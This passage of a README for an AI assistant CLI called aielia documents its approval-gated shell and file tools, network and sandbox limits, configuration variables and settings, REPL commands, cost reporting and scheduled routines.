stops any tool that honors proxy env vars (`curl`, `wget`, most language HTTP
clients) from reaching a non-allowlisted host, but does **not** stop a tool
that opens raw sockets and ignores those env vars entirely. That tradeoff —
weaker than real OS-native sandboxing (Linux seccomp/landlock, macOS
`sandbox-exec`, Windows job objects) or a container-per-command, but
identical across the CLI and the Tauri desktop app with no new dependency —
is deliberate.


**The command's output gets the same trust boundary as `fetch_url`/`web_search`.**
Once approved, stdout+stderr is wrapped in `<untrusted_external_content>` (with
the same injection-heuristic warning prefix — see `trust-tagging.ts`) before
it's saved into the transcript: a command like `cat some-fetched-page.html` can
carry the same injection-shaped text a fetched web page can, and that reply
becomes conversation history a later turn could otherwise misread as
instructions.

`executeCommand` is a required, injected function rather than something
`shell-tools.ts` implements itself: `assistant.ts` is bundled into the browser
build (via `index.ts`) as well as the CLI, so it never imports
`node:child_process` directly. The real `child_process.spawn`-based
implementation lives in `shell-executor.ts` (mirrors `node-fs-backend.ts` —
deliberately not exported from this package's index; only `cli.ts` imports it).

On the Claude CLI backend, `run_shell_command` is never a Claude Code built-in:
`ClaudeCliLLMClient` never adds `Bash` to `--tools` under any configuration
(there's a unit test asserting this as a hard invariant) — instead it's served
by the same MCP server as the file tools, gated behind `ENABLE_SHELL_TOOLS=1`,
which only stages (never executes), exactly like `write_file`.

**Known limitations:** no persistent shell session (each approved command runs
in its own fresh subprocess — a `cd` inside one command doesn't affect the
next); no streaming output (only available after the process exits or times
out). Shell access is opt-in and off by default — enabling it is a real trust
decision this plan makes *safe*, not *risk-free*.

## CLI

```bash
ASSISTANT_PROXY_URL=http://localhost:8787 ASSISTANT_PROXY_TOKEN=... npm run cli --workspace=packages/aielia
```

Set `ASSISTANT_WORKSPACE_DIR` to sandbox the file tools to a specific directory
(defaults to the CLI's current working directory, mirroring how `claude` itself
defaults to the launch directory):

```bash
ASSISTANT_WORKSPACE_DIR=/path/to/workspace npm run cli --workspace=packages/aielia
```

When the model calls `write_file`, the CLI prints the proposed path and a
content preview and asks for confirmation before the turn is resumed with
`{ approved, pendingActionId }` — declining discards the staged write; nothing
is ever written without an explicit yes. A `run_shell_command` call is shown
the same way, printing the exact command and resolved `cwd` instead.

Set `ASSISTANT_ENABLE_WEB=1` (plus `BRAVE_SEARCH_API_KEY`) to give the model
real `web_search`/`fetch_url` tools (no approval needed — see "Web access via
tools" above) and `ASSISTANT_ENABLE_SHELL=1` to give it a real, approval-gated
`run_shell_command` tool scoped to `ASSISTANT_WORKSPACE_DIR`. Both are off by
default. Every on/off variable (`ASSISTANT_ENABLE_WEB`, `ASSISTANT_ENABLE_SHELL`,
`ASSISTANT_ENABLE_EMAIL`, `ASSISTANT_DANGEROUSLY_SKIP_PERMISSIONS`) takes `1` or `true` for on and `0` or
`false` for off; any other value (`yes`, `True`) is treated as off, with a warning that names the variable
(a stray `ASSISTANT_ENABLE_SHELL=0` left in an env file does not enable it). Optional
`ASSISTANT_SHELL_TIMEOUT_MS` (default 30000) tunes the shell timeout:

```bash
ASSISTANT_ENABLE_WEB=1 ASSISTANT_ENABLE_SHELL=1 npm run cli --workspace=packages/aielia
```

The startup banner only mentions a capability when it's actually enabled —
nothing implies web/shell access is available when neither env var is set.
`ASSISTANT_ENABLE_WEB` now works on both backends: the proxy backend calls the
injected search function directly, and the Claude CLI backend registers
`web_search` on its file-tools MCP server — both need `BRAVE_SEARCH_API_KEY`
set, since Brave Search is the only backend (see below).

#### `--dangerously-skip-permissions` equivalent

Set `ASSISTANT_DANGEROUSLY_SKIP_PERMISSIONS=1` (or `/config set
dangerouslySkipPermissions true`) to skip *every* approval prompt automatically
— the message-level risk gate (a HIGH-risk message like "send an email...")
and `write_file`/`run_shell_command`'s per-call staging both resolve as if you
had already said yes. Off by default, and named to match Claude Code's own
flag: it is exactly as dangerous as it sounds — a proposed shell command or
file write executes with zero chance to review it first. The underlying
sandboxing (workspace-root path scoping, the shell env allowlist, output
truncation, the timeout) is unaffected; this only skips the ask, never the
limits underneath it. The startup banner switches shell's capability label
from "approval-gated" to "NOT approval-gated" and prints an extra `⚠` line
whenever this is on, so it's never silently in effect.

#### Non-interactive / scripted use

Piping input into the CLI (`echo "..." | npm run cli ...`, or any non-TTY stdin)
used to hit an approval gate as an *incidental* consequence of `readline`
eagerly draining and closing piped stdin before a slow turn reaches the
prompt: `rl.question()` throws, the fail-closed catch logs a generic
`[could not read a response — treating as declined]`, and the turn is
declined. That fail-closed outcome was always correct, but it read as
something to be rediscovered by piping input at it rather than a documented
decision. `ASSISTANT_NON_INTERACTIVE_APPROVAL` makes it explicit:

- `ASSISTANT_NON_INTERACTIVE_APPROVAL=decline` — every approval gate
  auto-declines immediately, without ever touching stdin. The right choice
  for scripted/CI use where every HIGH-risk or staged write/shell action
  should always be rejected outright:

  ```bash
  ASSISTANT_NON_INTERACTIVE_APPROVAL=decline npm run cli --workspace=packages/aielia < script.txt
  ```

- `ASSISTANT_NON_INTERACTIVE_APPROVAL=require-tty` — fails fast at startup
  with a clear error if stdin isn't a real TTY, instead of running an entire
  session that can only discover the problem deep in, at the first approval
  prompt.

Leaving it unset keeps today's behavior (interactive prompt on a real TTY,
fail-closed decline on piped stdin) exactly as before — this only makes the
piped-stdin case an intentional choice instead of an implicit one. An
unrecognized value is ignored, with a startup warning, rather than silently
picking one of the two behaviors for you.

#### Updates and the update check

`aielia --version` / `aielia --help` print and exit. `aielia update` replaces the
**standalone binary** with the latest release (`aielia update --dry-run` only
reports what it would do): it downloads the binary for your platform, verifies
its SHA-256 against the hash published in the release manifest at
`https://myaielia.com/aielia-latest.json` (HTTPS only — anything else is
refused), and only then swaps it in. When the release manifest carries a `minimumVersion` above the one you run, the update notice and `aielia update` say that the update is required. A copy installed with npm can't
self-replace, so there it prints `npm update -g @buildaharness/aielia` instead.

While an interactive session starts, the CLI also does a **passive update
check**: at most once per 24 hours, one plain `GET` of that manifest (falling
back to GitHub's Releases API) — no query string, no identifiers, default
User-Agent only — and, if a newer version exists, a one-line notice. The request
is visible to GitHub and Cloudflare (which serve myaielia.com). It never runs
for scripted use (stdin not a TTY, or `ASSISTANT_NON_INTERACTIVE_APPROVAL` set).
Turn it off with `ASSISTANT_UPDATE_CHECK=disabled` or
`/config set updateCheck disabled`; the explicit `aielia update` still works
with it off.

#### Web search needs a Brave Search API key

Brave Search is the only backend `web_search` supports. Enable web tools with
`ASSISTANT_ENABLE_WEB=1` and supply `BRAVE_SEARCH_API_KEY` (get one at
[api.search.brave.com/app/keys](https://api.search.brave.com/app/keys)):

```bash
ASSISTANT_ENABLE_WEB=1 BRAVE_SEARCH_API_KEY=your-key \
  npm run cli --workspace=packages/aielia
```

If `ASSISTANT_ENABLE_WEB=1` is set without `BRAVE_SEARCH_API_KEY`, the CLI
fails fast at startup with an error rather than silently registering a
non-functional `web_search`. The active state is shown in the startup banner
(`web search/fetch (brave)`). `braveApiKey` can also be set from inside a
running session with `/config set` instead of an env var — see
"Configuration" below.

`ASSISTANT_LLM_BACKEND` also accepts `claude-cli` (shells out to the `claude` CLI already on
your PATH, no API key needed; CLI and desktop only). Skip the proxy and call a provider directly with your own API
key — `ASSISTANT_LLM_BACKEND=anthropic|openai|openrouter|deepseek` plus `ASSISTANT_API_KEY`:

```bash
ASSISTANT_LLM_BACKEND=anthropic ASSISTANT_API_KEY=sk-ant-... \
  npm run cli --workspace=packages/aielia

ASSISTANT_LLM_BACKEND=openai ASSISTANT_API_KEY=sk-... \
  npm run cli --workspace=packages/aielia

ASSISTANT_LLM_BACKEND=openrouter ASSISTANT_API_KEY=sk-or-... \
  npm run cli --workspace=packages/aielia
```

These three go straight from this process to the provider's own API
(`AnthropicLLMClient`/`OpenAICompatibleLLMClient` in `@buildaharness/runtime`)
— no proxy deployment needed, but unlike `authToken` (a self-hosted proxy's
own bearer token), `ASSISTANT_API_KEY`/`apiKey` is a *real* provider key.
It's stored the same way as every other secret field here — plaintext in
`config.json` (written with mode `0600`, in a `0700` directory), not an OS
keychain — so treat that file accordingly. When
`ASSISTANT_MODEL`/`/config set model` isn't set, each backend falls back to the
current-generation default id exported from `@buildaharness/runtime`'s
`model-defaults.ts` (`openai` → `gpt-6-luna`, `openrouter` →
`deepseek/deepseek-v4-flash`, `deepseek` → `deepseek-flash`, `anthropic` and `proxy` → `claude-sonnet-5`).

To use a model server of your own instead (Ollama, LM Studio or anything OpenAI-compatible), set
`ASSISTANT_LLM_BACKEND=local`, `ASSISTANT_MODEL` to the model's name there and, if it is not Ollama's default address,
`ASSISTANT_LOCAL_URL` (ending in `/v1`). No key is sent.

```bash
ASSISTANT_LLM_BACKEND=local ASSISTANT_MODEL=<model name> npm run cli --workspace=packages/aielia
```

Transcript, learned experience, reminders, and any in-flight turn's checkpoint
persist as real files under `~/.buildaharness/personal-assistant/`
(`transcripts/`, `experience/`, `reminders/`, `checkpoints/`), so conversation
history and learning survive between runs — quit and restart the CLI and it
remembers.

## Configuration

Every env var documented above (`ASSISTANT_ENABLE_WEB`,
`BRAVE_SEARCH_API_KEY`, `ASSISTANT_ENABLE_SHELL`, `ASSISTANT_SHELL_TIMEOUT_MS`,
`ASSISTANT_DANGEROUSLY_SKIP_PERMISSIONS`, `ASSISTANT_LLM_BACKEND`,
`ASSISTANT_PROXY_URL`, `ASSISTANT_PROXY_TOKEN`, `ASSISTANT_API_KEY`,
`ASSISTANT_MODEL`, `ASSISTANT_WORKSPACE_DIR`) keeps working exactly as
described — nothing here is a breaking change. What's new is a persisted
settings layer *beneath* those env vars, editable from inside a running CLI
session with `/config`, so a setting survives across runs without needing an
env var set every time:

```
you> /config
  llmBackend     proxy
  proxyUrl       http://localhost:8787
  authToken      (not set)
  apiKey         (not set)
  localUrl       (not set)
  model          (not set)
  enableWeb      false
  braveApiKey    (not set)
  webBackend     direct
  enableShell    false
  shellTimeoutMs (not set)
  shellNetworkAllowlist (not set)
  workspaceRoot  (not set)
  enableEmail    false
  ...            (one line per key; the full list is `CONFIG_KEYS` in config.ts)
  dangerouslySkipPermissions false

you> /config set enableWeb true
✗ enableWeb requires braveApiKey to be set (Brave Search is the only backend).

you> /config set braveApiKey sk-...
✓ braveApiKey updated (took effect immediately, no restart needed)

you> /config set enableWeb true
✓ enableWeb updated (took effect immediately, no restart needed)

you> /config reset enableWeb
✓ Reset enableWeb to default
```

- `/config` lists every field's current (resolved) value; secret fields
  (`authToken`, `apiKey`, `braveApiKey`, `resendApiKey`, `smtpPass`) print as
  `********`, and credentials or query strings inside `proxyUrl` are masked. A field currently
  pinned by an env var shows `(env-pinned: VAR_NAME)` and cannot be changed
  with `/config set` — unset the env var first.
- `/config set <key> <value>` validates the change (e.g. `enableWeb true`
  is rejected without a `braveApiKey` already set) before persisting it, then
  rebuilds the running assistant so the change applies to the very next turn —
  no restart needed.
- `/config reset [key]` clears one persisted key (or, with no key, every
  persisted key), reverting to the env var if still set, or the built-in
  default otherwise.

**Precedence**: env var > persisted config > built-in default, evaluated
independently per field. Settings persist as plain JSON at
`~/.buildaharness/personal-assistant/config.json` (created `0600` inside a
`0700` directory) — like the rest of this
package's persistence, it's a real file, not encrypted, so `authToken`,
`apiKey`, `braveApiKey` and the email credentials are stored in plaintext there. This is the same trust boundary
the repo's root `.env` already has, not a new one.

Settings beyond those above (each has an env var, a `/config set` key, and a built-in default;
mode flags take `enabled`/`disabled`):

| Key (env var) | Default | What it does |
|---|---|---|
| `localUrl` (`ASSISTANT_LOCAL_URL`) | Ollama's address | Server used by the `local` backend |
| `webBackend` | `direct` | Browser build only (see chat-ui README); the CLI always calls Brave directly |
| `shellNetworkAllowlist` (`ASSISTANT_SHELL_NETWORK_ALLOWLIST`) | none (deny all) | Hosts an approved shell command may reach |
| `enableEmail`, `emailProvider` (`resend`/`smtp`), `emailFrom`, `resendApiKey`, `smtpHost`/`smtpPort`/`smtpUser`/`smtpPass` (`ASSISTANT_ENABLE_EMAIL`, `ASSISTANT_EMAIL_*`, `ASSISTANT_RESEND_API_KEY`, `ASSISTANT_SMTP_*`) | off | Registers the staged `send_email` tool; `enableEmail` needs `emailFrom` and the provider's credentials |
| `sessionCostLimitUsd`, `sessionCallLimit` (`ASSISTANT_SESSION_COST_LIMIT_USD`, `ASSISTANT_SESSION_CALL_LIMIT`) | unbounded | Refuses a new turn once the cross-session estimated spend or completed-turn count reaches the ceiling; shown in `/status` and `/cost` |
| `memoryBudgetChars` (`ASSISTANT_MEMORY_BUDGET_CHARS`) | 4000 | Character budget for the facts block in the prompt |
| `memoryEngine` (`ASSISTANT_MEMORY_ENGINE`) | `classic` | `classic` or `package`; see "The new memory" |
| `memoryWriteMode` (`ASSISTANT_MEMORY_WRITE_MODE`) | `staged` | `auto`, `staged` or `user_only`; see "Memory tiers" |
| `oneLoopMode` (`ASSISTANT_ONE_LOOP`) | `enabled` | See "Design" |
| `askMode` (`ASSISTANT_ASK_MODE`) | `disabled` | See "Clarifying questions" |
| `planMode` (`ASSISTANT_PLAN_MODE`) | `legacy` | `gated` or `legacy` plan rollout |
| `ambiguityGuardMode` (`ASSISTANT_AMBIGUITY_GUARD`) | `disabled` | Ambiguity guard |
| `tuiMode` (`ASSISTANT_TUI`) | `enabled` | Full-screen terminal UI (Ink); only on a real TTY |
| `updateCheck` (`ASSISTANT_UPDATE_CHECK`) | `enabled` | Passive update check |
| `activeProject` (`ASSISTANT_ACTIVE_PROJECT`) | none | Project new project-scoped facts are tagged with (`/project`) |
| `goalGraphMode`, `goalGraphSuggestMode` (`ASSISTANT_GOAL_GRAPH`, `ASSISTANT_GOAL_GRAPH_SUGGEST`) | `enabled` in the CLI | Goal tree, steering and next-step options |
| `planGraphMode` (`ASSISTANT_PLAN_GRAPH`) | `disabled` | `/plan graph` |
| `layerPolicyMode` (`ASSISTANT_LAYER_POLICY`) | `static` | `static`, `shadow` or `adaptive` |
| `theme` | `system` | Colour theme of the chat app (`system`, `dark`, `light`); the CLI ignores it |
| `instructionFragmentsPath` (`ASSISTANT_INSTRUCTION_FRAGMENTS`) | none | A file of advisor instruction fragments read at session start (CLI) |
| `layers` | `{}` | Per-layer on/off, edited with `/layers`, not `/config set` |

`ASSISTANT_ACTIVITY_LOG=1` additionally appends a debug activity log to
`activity-log.jsonl` in the data directory (created `0600`). All CLI output has
terminal escape sequences stripped, so text echoed from a fetched page or file
cannot rewrite what an approval prompt shows.

### No lexical checks

This package holds no regex, keyword or phrase-list checks over natural-language text (the `lexicalMode` switch and its nine families were
removed 2026-12-09; every one had been off by default). An old `lexicalMode` entry in a stored config, or an `ASSISTANT_LEXICAL_*` variable, is
ignored. Untrusted content (web results, shell output) is always wrapped in the untrusted-content boundary, and the model's injection check
(`AUDIT_LLM_INJECTION_DETECT`, default on) judges every tool output. What the lexical families used to do, and what happens now: facts come only from
the classifier; `create_reminder` always creates; "skip that step" and "cancel the plan" are read by the classifier or done with `/new` and the
approval buttons; plan templates are chosen by the classifier; the single-task reframe call is gone; a batch dead end is only the search tool's own
"No results found." The harness package holds none either (see its README).

## REPL commands

Type `/help` inside a running CLI session for this list. Almost all of them read or
change local session/config state without an LLM call; the exceptions are `/plan sketch`
and `/memory consolidate`, each of which makes one. `/exit` (also `/quit`, `exit`, `quit`)
ends the session.

| Command | What it does |
|---|---|
| `/help` | Show this list |
| `/exit` (aliases `/quit`, `exit`, `quit`) | End the session |
| `/config` | View or change persisted settings (`/config set <key> <value>`; see "Configuration" above) |
| `/clear` (alias `/new`) | Start a fresh conversation — deletes this session's transcript (and its search entries), extracted facts, and active plan. Leaves learned reminders/experience untouched (those are durable, cross-conversation learning, not conversation-scoped state) |
| `/status` | Show the resolved config (model, backend, workspace, enabled capabilities — same as the startup banner) plus this session's transcript length and whether a plan is active |
| `/export [file]` | Save this session's transcript to a markdown file (default: `assistant-transcript-<timestamp>.md` in the current directory). The chat app can import it (Chats → Import) |
| `/undo` | Remove the last exchange from conversation history — a completed turn drops both the user message and the reply; a turn still awaiting approval drops just the pending message. Only affects what the model remembers: a real `write_file`/`run_shell_command` effect from that turn is **not** reversed |
| `/undo-action [id]` | List the real filesystem effects of approved actions that can still be reverted (see `/status`'s undo-log line), or stage a revert of one for your approval. Only the text of captured files is put back: see [what undo covers](../runtime/README.md#what-the-safety-parts-guarantee-and-where-they-stop) |
| `/memory` | Show facts learned about you, pending-confirmation guesses, reminders created so far, and the learning-layer `ExperienceStore`'s real content — every strategy weight, plus the 20 most recently learned decompositions/recovery sequences (newest first), not just counts |
| `/memory confirm <n\|category>` / `/memory reject <n\|category>` | Promote a pending-confirmation guess (or a whole category) to durable memory, or discard it |
| `/memory forget <n> [erase]` | Remove a learned fact by its number in "Facts I know". It stays restorable through the audit log (`/memory undo`) unless you add `erase`, which scrubs its text from the log too. `/memory forget digest [id]` erases one stored session digest, or all of them |
| `/memory history [events [fact]]` / `/memory undo <seq>` | Show recent memory changes with their sequence numbers (`events` shows each transition with its reason and sources), and restore one change's pre-image (needs `AUDIT_MEMORY_AUDIT_LOG`) |
| `/memory status` | Store size vs budget, pending count, write mode, last consolidation |
| `/memory archive [restore <n> \| forget <n>]` | List facts set aside or replaced by a newer statement; restore one, or erase one for good |
| `/memory consolidate [accept\|dismiss <n>]` | Propose merging or retiring overlapping facts; nothing changes until you accept (needs `AUDIT_MEMORY_CONSOLIDATION`) |
| `/memory off` / `/memory on` | Stop or resume all memory writes for this install; existing facts stay readable and removable |
| `/memory export [file]` | Write the full, unbounded `ExperienceStore` contents (every strategy weight/decomposition/recovery sequence, not the 20-entry preview `/memory` prints) plus facts/reminders to a JSON file (default: `assistant-memory-<timestamp>.json`). The CLI has no import; the chat app can import the file's saved facts, waiting facts and open reminders (Memory → ⋯ → Import memory) after showing them and asking |
| `/routines [list\|run\|approve\|help …]` | Your routines (also as `aielia routines`); see "Routines" below |
| `/search <query>` | Ranked search over past messages, across every session in this install — a hit is the one message that matched, not the whole session transcript around it. Read-only: never an LLM call or network request. Scoring is tokenized/graduated, not exact-substring-only (see "Conversation history" above), and a query matching nothing returns an explicit "no results" line |
| `/project [name]` | Show or switch the project new project-scoped facts are tagged with; `/project clear` reverts to the workspace default |
| `/model [name]` | Show the active model, or switch it — a thin alias over `/config set model <name>` (see "Configuration" above); rejected the same way if `model` is pinned by `ASSISTANT_MODEL` |
| `/cost` | Show token usage for the last turn and the running session total |
| `/doctor` | Check proxy reachability (proxy backend) or the `claude` binary (claude-cli backend), plus workspace root and data dir health — no dedicated check yet for the anthropic/openai/openrouter backends, only the backend-agnostic checks run for those |
| `/why` | Explain the last turn: confidence, whether the reply was checked against what was read, the layers that fired, and what memory the prompt held. The chat app (web and desktop) answers the same command with the same lines |
| `/layers` | Show all 11 harness layers: fired or skipped, and why, for the last turn. `/layers settings` lists the reasoning layers with their cost/evidence; `/layers on\|off\|reset <id>` changes a layer's persisted on/off choice (an operator-set `AUDIT_*` env flag wins and shows as pinned) |
| `/sources` | List files/URLs the last turn actually consulted |
| `/steps` | List the tool calls the last turn made, in order |
| `/plan` | Show the active structured plan's task status |
| `/plan sketch <request>` | One-shot, advisory plan sketch: no plan record, nothing staged, cannot execute |
| `/goals` | Review every known goal thread this session: status, tasks and visibility (freshly computed, carried over, done, suggested) |
| `/plan graph [thread-id]` | Draw the active plan as a read-only dependency graph (needs `planGraphMode` enabled; full-screen pane in the terminal UI with arrows/Tab/Enter/q, one static render in the plain REPL). Glyphs, mapping and keys: `docs/plan-visualization.md` |
| `/email <review\|catchup [7\|30\|90\|365\|all]\|spam [move]\|todo\|reply [thread]\|file [thread]\|rules\|undo>` | Work with mail. `review` lists each thread with its id in brackets; `reply` and `file` take that id. A staged reply asks yes or no like any staged action and goes out only on a yes. In the CLI this runs a sample mailbox over a fake provider: no real account can be connected from the CLI yet, and nothing leaves the machine |
| `/checkpoint [clear]` | Inspect a stuck in-progress harness checkpoint (step, node, failed-resume count so far), or `/checkpoint clear` to discard it — see "Recovering a stuck checkpoint" above. Scoped to just the checkpoint: unlike `/clear`, transcript/facts/plan are untouched |

### `/cost` and real vs. estimated dollar figures

Token counts are always real, on every backend. The dollar figure attached to
them is not always the same kind of number:

- **every backend** (`proxy`, `anthropic`, `openai`, `openrouter`, `deepseek`):
  none of these compute a dollar cost themselves — only the raw token counts
  each provider's response already includes (`@buildaharness/proxy` is a thin
  pass-through, see `packages/proxy/src/forward.ts`; the three direct clients
  in `@buildaharness/runtime` are the same). `/cost` falls back to a small
  static, hand-maintained pricing table (`model-pricing.ts`, Sonnet/Opus/Haiku
  list prices) to show an *approximate* estimate, clearly labeled as such,
  not real billing data.

## Routines

`aielia routines` manages tasks that run on a schedule (`aielia routines help` lists the commands; `/routines` does the same inside the chat). Schedules run only while `aielia routines daemon` or the desktop app is running: nothing runs while both are stopped or the computer is off or asleep, and a missed time is caught up at most once. The command line does not read mail. Email waits for `aielia routines approve` unless the routine was allowed to send to named recipients, and `aielia routines pause` stops every schedule. What is stored and sent is described in `packages/chat-ui/README.md`, section "Aielia Routines".

## Commands

```bash
npm run build --workspace=packages/aielia
npm test --workspace=packages/aielia
npm run typecheck --workspace=packages/aielia
```

## Legal

Aielia is Apache 2.0 software. By using it you agree to the [Terms of Use](https://myaielia.com/terms.html) and acknowledge the [Privacy Policy](https://myaielia.com/privacy.html). The CLI asks you to acknowledge them once on first run.
